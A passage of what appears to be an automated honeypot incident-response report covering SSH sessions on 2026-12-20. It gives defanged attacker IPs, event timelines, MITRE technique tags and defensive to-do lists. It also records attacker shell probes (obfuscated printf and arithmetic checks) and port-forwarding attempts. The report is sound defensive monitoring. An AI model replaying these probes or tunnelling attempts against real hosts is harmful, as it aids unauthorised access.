**Recommended Actions:**
- [ ] Submit `197.248.178[.]226` to AbuseIPDB if not already reported
- [ ] Block `197.248.178[.]226` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3e4595396cce

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-20 03:43 |
| **Last Seen** | 2026-12-20 03:44 |
| **Session Duration** | 18s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f372fb63a798e03e63e1183c5fb05ba4_small_control'"'"' '"'"'check_f372fb63a798e03e63e1183c5fb05ba4'"'"'', printf '\n%s|%s\n' 'check_f372fb63a798e03e63e1183c5fb05ba4_small_control' 'check_f372fb63a798e03e63e1183c5fb05ba4', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f372fb63a798e03e63e1183c5fb05ba4_small_math'"'"' "$((509*932+49))"', (509*932+49, printf '\n%s|%s\n' 'check_f372fb63a798e03e63e1183c5fb05ba4_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:43:54` | `cowrie.session.connect` |
| `2026-12-20 03:43:55` | `cowrie.client.version` |
| `2026-12-20 03:43:55` | `cowrie.client.kex` |
| `2026-12-20 03:44:01` | `cowrie.login.success` |
| `2026-12-20 03:44:05` | `cowrie.client.size` |
| `2026-12-20 03:44:06` | `cowrie.session.params` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| `2026-12-20 03:44:08` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ca273d71f5ae

| Field | Detail |
|---|---|
| **Source IP** | `122.199.225[.]53` |
| **First Seen** | 2026-12-20 03:46 |
| **Last Seen** | 2026-12-20 03:46 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:46:00` | `cowrie.session.connect` |
| `2026-12-20 03:46:00` | `cowrie.client.version` |
| `2026-12-20 03:46:00` | `cowrie.client.kex` |
| `2026-12-20 03:46:01` | `cowrie.login.success` |
| `2026-12-20 03:46:03` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `122.199.225[.]53` to AbuseIPDB if not already reported
- [ ] Block `122.199.225[.]53` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3018d6c1baec

| Field | Detail |
|---|---|
| **Source IP** | `103.91.246[.]101` |
| **First Seen** | 2026-12-20 03:47 |
| **Last Seen** | 2026-12-20 03:48 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:47:56` | `cowrie.session.connect` |
| `2026-12-20 03:47:56` | `cowrie.client.version` |
| `2026-12-20 03:47:57` | `cowrie.client.kex` |
| `2026-12-20 03:47:58` | `cowrie.login.success` |
| `2026-12-20 03:48:01` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.91.246[.]101` to AbuseIPDB if not already reported
- [ ] Block `103.91.246[.]101` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-55f30aeee756

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-20 03:51 |
| **Last Seen** | 2026-12-20 03:52 |
| **Session Duration** | 27s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f06cf42393ec040b341349bf2bd1e756_small_control'"'"' '"'"'check_f06cf42393ec040b341349bf2bd1e756'"'"'', printf '\n%s|%s\n' 'check_f06cf42393ec040b341349bf2bd1e756_small_control' 'check_f06cf42393ec040b341349bf2bd1e756', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f06cf42393ec040b341349bf2bd1e756_small_math'"'"' "$((732*67+51))"', (732*67+51, printf '\n%s|%s\n' 'check_f06cf42393ec040b341349bf2bd1e756_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:51:37` | `cowrie.session.connect` |
| `2026-12-20 03:51:39` | `cowrie.client.version` |
| `2026-12-20 03:51:39` | `cowrie.client.kex` |
| `2026-12-20 03:51:45` | `cowrie.login.success` |
| `2026-12-20 03:51:48` | `cowrie.client.size` |
| `2026-12-20 03:51:49` | `cowrie.session.params` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| `2026-12-20 03:51:50` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-26e6bea977fc

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-20 04:17 |
| **Last Seen** | 2026-12-20 04:17 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 04:17:01` | `cowrie.session.connect` |
| `2026-12-20 04:17:01` | `cowrie.client.version` |
| `2026-12-20 04:17:01` | `cowrie.client.kex` |
| `2026-12-20 04:17:02` | `cowrie.login.success` |
| `2026-12-20 04:17:02` | `cowrie.direct-tcpip.request` |
| `2026-12-20 04:17:02` | `cowrie.direct-tcpip.ja4` |
| `2026-12-20 04:17:02` | `cowrie.direct-tcpip.data` |
| `2026-12-20 04:17:02` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-24b5c7097e2b

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]228` |
| **First Seen** | 2026-12-20 04:20 |
| **Last Seen** | 2026-12-20 04:20 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c2232b74e725b5a992fe5900553b6b41_small_control'"'"' '"'"'check_c2232b74e725b5a992fe5900553b6b41'"'"'', printf '\n%s|%s\n' 'check_c2232b74e725b5a992fe5900553b6b41_small_control' 'check_c2232b74e725b5a992fe5900553b6b41', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c2232b74e725b5a992fe5900553b6b41_small_math'"'"' "$((847*224+36))"', (847*224+36, printf '\n%s|%s\n' 'check_c2232b74e725b5a992fe5900553b6b41_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 04:20:37` | `cowrie.session.connect` |
| `2026-12-20 04:20:37` | `cowrie.client.version` |
| `2026-12-20 04:20:37` | `cowrie.client.kex` |
| `2026-12-20 04:20:38` | `cowrie.login.success` |
| `2026-12-20 04:20:38` | `cowrie.client.size` |
| `2026-12-20 04:20:39` | `cowrie.session.params` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| `2026-12-20 04:20:39` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]228` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]228` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cca91bdd44d7

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-20 04:21 |
| **Last Seen** | 2026-12-20 04:21 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 04:21:48` | `cowrie.session.connect` |
| `2026-12-20 04:21:48` | `cowrie.client.version` |
| `2026-12-20 04:21:48` | `cowrie.client.kex` |
| `2026-12-20 04:21:48` | `cowrie.login.success` |
| `2026-12-20 04:21:48` | `cowrie.direct-tcpip.request` |
| `2026-12-20 04:21:49` | `cowrie.direct-tcpip.ja4` |
| `2026-12-20 04:21:49` | `cowrie.direct-tcpip.data` |
| `2026-12-20 04:21:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3886cb4ac17e

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]228` |
| **First Seen** | 2026-12-20 04:22 |
| **Last Seen** | 2026-12-20 04:22 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_78ce491147818ee36e579621a689a1a1_small_control'"'"' '"'"'check_78ce491147818ee36e579621a689a1a1'"'"'', printf '\n%s|%s\n' 'check_78ce491147818ee36e579621a689a1a1_small_control' 'check_78ce491147818ee36e579621a689a1a1', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_78ce491147818ee36e579621a689a1a1_small_math'"'"' "$((20*868+81))"', (20*868+81, printf '\n%s|%s\n' 'check_78ce491147818ee36e579621a689a1a1_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 04:22:04` | `cowrie.session.connect` |
| `2026-12-20 04:22:04` | `cowrie.client.version` |
| `2026-12-20 04:22:04` | `cowrie.client.kex` |
| `2026-12-20 04:22:05` | `cowrie.login.success` |
| `2026-12-20 04:22:06` | `cowrie.client.size` |
| `2026-12-20 04:22:06` | `cowrie.session.params` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| `2026-12-20 04:22:07` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]228` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]228` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-83d99abae6f1

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]228` |
| **First Seen** | 2026-12-20 04:23 |
| **Last Seen** | 2026-12-20 04:23 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_bcaaff2ba61333415476578c34d877f7_small_control'"'"' '"'"'check_bcaaff2ba61333415476578c34d877f7'"'"'', printf '\n%s|%s\n' 'check_bcaaff2ba61333415476578c34d877f7_small_control' 'check_bcaaff2ba61333415476578c34d877f7', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_bcaaff2ba61333415476578c34d877f7_small_math'"'"' "$((443*909+90))"', (443*909+90, printf '\n%s|%s\n' 'check_bcaaff2ba61333415476578c34d877f7_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 04:23:28` | `cowrie.session.connect` |
| `2026-12-20 04:23:28` | `cowrie.client.version` |
| `2026-12-20 04:23:28` | `cowrie.client.kex` |
| `2026-12-20 04:23:29` | `cowrie.login.success` |
| `2026-12-20 04:23:31` | `cowrie.client.size` |
| `2026-12-20 04:23:31` | `cowrie.session.params` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| `2026-12-20 04:23:31` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]228` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]228` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (181) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-4108e58b5d78 | HIGH | `195.178.110[.]228` | 2026-12-20 04:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3dcf525f0c24 | HIGH | `195.178.110[.]228` | 2026-12-20 04:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5960c66fe764 | HIGH | `195.178.110[.]228` | 2026-12-20 04:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-42e66c44c6b8 | HIGH | `195.178.110[.]232` | 2026-12-20 05:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-35f747c2525f | HIGH | `195.178.110[.]232` | 2026-12-20 05:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-59a7c77524f2 | HIGH | `195.178.110[.]232` | 2026-12-20 05:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f23771b9d9ea | HIGH | `195.178.110[.]232` | 2026-12-20 05:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-671935983d70 | HIGH | `195.178.110[.]232` | 2026-12-20 05:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-805d5fe64c22 | HIGH | `195.178.110[.]232` | 2026-12-20 05:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-93106753fc1f | HIGH | `195.178.110[.]232` | 2026-12-20 05:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-473400fef654 | HIGH | `195.178.110[.]232` | 2026-12-20 05:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ea53a31b9edf | HIGH | `195.178.110[.]232` | 2026-12-20 05:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d964e559d666 | HIGH | `195.178.110[.]232` | 2026-12-20 05:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-24ce669df01c | HIGH | `195.178.110[.]232` | 2026-12-20 05:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5796bc2f4e72 | HIGH | `195.178.110[.]232` | 2026-12-20 05:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1463506a52e1 | HIGH | `69.181.53[.]193` | 2026-12-20 05:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0d83b4d653e0 | HIGH | `195.178.110[.]232` | 2026-12-20 05:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0f925a2ed960 | HIGH | `195.178.110[.]232` | 2026-12-20 05:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c472cb74ef59 | HIGH | `195.178.110[.]232` | 2026-12-20 05:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fbe5ebe267c1 | HIGH | `195.178.110[.]232` | 2026-12-20 05:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-14624cc877e5 | HIGH | `195.178.110[.]232` | 2026-12-20 05:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4892976a8f4d | HIGH | `195.178.110[.]232` | 2026-12-20 05:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f691d846597b | HIGH | `195.178.110[.]232` | 2026-12-20 05:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-522c0fbcbc32 | HIGH | `195.178.110[.]232` | 2026-12-20 05:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d2ec71ffa617 | HIGH | `195.178.110[.]232` | 2026-12-20 05:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a2e545c697f7 | HIGH | `40.121.200[.]75` | 2026-12-20 05:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ff9bc7c100f3 | HIGH | `195.178.110[.]232` | 2026-12-20 05:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ce1940b2a502 | HIGH | `195.178.110[.]232` | 2026-12-20 05:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-53516339cc1c | HIGH | `195.178.110[.]232` | 2026-12-20 05:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-18968c7ac0ce | HIGH | `195.178.110[.]232` | 2026-12-20 05:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-478e3c37e66d | HIGH | `195.178.110[.]232` | 2026-12-20 05:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d11e84f0c043 | HIGH | `195.178.110[.]232` | 2026-12-20 05:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d8bd3da902b1 | HIGH | `195.178.110[.]232` | 2026-12-20 05:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5311c8d05016 | HIGH | `45.194.92[.]131` | 2026-12-20 05:41 | Y | 2 | 0 | `T1078` |
| IR-aecbdcc8f8cb | HIGH | `195.178.110[.]232` | 2026-12-20 05:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2f340f2c700d | HIGH | `195.178.110[.]232` | 2026-12-20 05:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-95c11c47e9c6 | HIGH | `195.178.110[.]232` | 2026-12-20 05:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-42eb22c0bcc6 | HIGH | `195.178.110[.]232` | 2026-12-20 05:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e64895a3805d | HIGH | `195.178.110[.]232` | 2026-12-20 05:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-669fb2d01b17 | HIGH | `35.206.183[.]112` | 2026-12-20 05:59 | Y | 2 | 0 | `T1078` |
| IR-2751fb628d39 | HIGH | `35.206.183[.]112` | 2026-12-20 05:59 | Y | 1 | 0 | `T1078` |
| IR-32fd8f76cd22 | HIGH | `35.206.183[.]112` | 2026-12-20 05:59 | Y | 2 | 0 | `T1078` |
| IR-1463fb545705 | HIGH | `35.206.183[.]112` | 2026-12-20 05:59 | Y | 0 | 0 | `T1078` |
| IR-543336cd5dae | HIGH | `35.206.183[.]112` | 2026-12-20 05:59 | Y | 13 | 0 | `T1078` |
| IR-d2561e5288b5 | HIGH | `195.178.110[.]227` | 2026-12-20 06:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-752978395b65 | HIGH | `195.178.110[.]227` | 2026-12-20 06:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4aa96c9676ce | HIGH | `195.178.110[.]227` | 2026-12-20 06:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-571a2067e080 | HIGH | `195.178.110[.]227` | 2026-12-20 06:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-694b68b6ca39 | HIGH | `195.178.110[.]227` | 2026-12-20 06:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ca0c783afe3b | HIGH | `195.178.110[.]227` | 2026-12-20 06:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8b7c50b3c60c | HIGH | `195.178.110[.]227` | 2026-12-20 06:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b7b118f5ac8f | HIGH | `35.210.10[.]117` | 2026-12-20 06:14 | Y | 2 | 0 | `T1078` |
| IR-78f207cd2307 | HIGH | `195.178.110[.]227` | 2026-12-20 06:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cb20796b0ead | HIGH | `195.178.110[.]227` | 2026-12-20 06:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6739b358ac71 | HIGH | `195.178.110[.]227` | 2026-12-20 06:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-eb61b9fa4265 | HIGH | `195.178.110[.]227` | 2026-12-20 06:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d9f755bfc719 | HIGH | `195.178.110[.]227` | 2026-12-20 06:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d7ecd47767cb | HIGH | `195.178.110[.]227` | 2026-12-20 06:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-10277737bc04 | HIGH | `35.210.106[.]159` | 2026-12-20 06:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7aed20f76caa | HIGH | `195.178.110[.]227` | 2026-12-20 06:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-27acd6e3d6b9 | HIGH | `195.178.110[.]227` | 2026-12-20 06:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5286b09def6f | HIGH | `195.178.110[.]227` | 2026-12-20 06:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-85e7f3c97f08 | HIGH | `195.178.110[.]227` | 2026-12-20 06:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-685a09c6d5e4 | HIGH | `195.178.110[.]227` | 2026-12-20 06:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5bcf280dcedb | HIGH | `195.178.110[.]227` | 2026-12-20 06:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4f2a06c41190 | HIGH | `195.178.110[.]227` | 2026-12-20 06:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9c7e673f1eed | HIGH | `77.90.185[.]29` | 2026-12-20 06:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-717323e82319 | HIGH | `195.178.110[.]227` | 2026-12-20 06:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-840fedc6b2b3 | HIGH | `102.210.148[.]92` | 2026-12-20 06:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0c8284a0b061 | HIGH | `182.253.170[.]14` | 2026-12-20 06:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d8033473c15a | HIGH | `195.178.110[.]227` | 2026-12-20 06:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-94a1db2e91fc | HIGH | `195.178.110[.]227` | 2026-12-20 06:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-23dd4e89ccf3 | HIGH | `80.94.95[.]118` | 2026-12-20 06:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fe9796ca9f38 | HIGH | `35.210.123[.]92` | 2026-12-20 06:35 | Y | 2 | 0 | `T1078` |
| IR-1ff06d1704c1 | HIGH | `195.178.110[.]227` | 2026-12-20 06:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ac64c92619ef | HIGH | `195.178.110[.]227` | 2026-12-20 06:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4c337074ee44 | HIGH | `195.178.110[.]227` | 2026-12-20 06:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7d77656b331e | HIGH | `195.178.110[.]227` | 2026-12-20 06:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ad1bdbb2c3b3 | HIGH | `195.178.110[.]227` | 2026-12-20 06:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f9b8628f7d56 | HIGH | `195.178.110[.]227` | 2026-12-20 06:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6973f1d5abd6 | HIGH | `195.178.110[.]227` | 2026-12-20 06:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d3128bd16063 | HIGH | `195.178.110[.]227` | 2026-12-20 06:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3512e49d5c9d | HIGH | `195.178.110[.]227` | 2026-12-20 06:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-86b456032552 | HIGH | `195.178.110[.]227` | 2026-12-20 06:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-114b879f12ef | HIGH | `193.32.162[.]84` | 2026-12-20 07:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7a6bd1fc70de | HIGH | `193.32.162[.]84` | 2026-12-20 07:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1bb94616bc2a | HIGH | `193.32.162[.]84` | 2026-12-20 07:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4c18bae760a4 | HIGH | `193.32.162[.]84` | 2026-12-20 07:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-66dd2cf8336a | HIGH | `193.32.162[.]84` | 2026-12-20 07:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3ccc90713c1c | HIGH | `193.32.162[.]84` | 2026-12-20 07:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1e1f45858a3b | HIGH | `206.189.233[.]193` | 2026-12-20 07:21 | Y | 0 | 0 | `T1078 · T1592` |
| IR-97d87a1e0d6f | HIGH | `193.32.162[.]84` | 2026-12-20 07:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-68c70b452011 | HIGH | `193.32.162[.]84` | 2026-12-20 07:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cce24fe9a926 | HIGH | `193.32.162[.]84` | 2026-12-20 07:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7ec178ffb80b | HIGH | `193.32.162[.]84` | 2026-12-20 07:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e624e5a39e95 | HIGH | `193.32.162[.]84` | 2026-12-20 08:00 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c3498cd07f72 | HIGH | `193.32.162[.]84` | 2026-12-20 08:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2f656f93952a | HIGH | `193.32.162[.]84` | 2026-12-20 08:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ce7f36b09aed | HIGH | `45.194.92[.]131` | 2026-12-20 08:04 | Y | 2 | 0 | `T1078` |
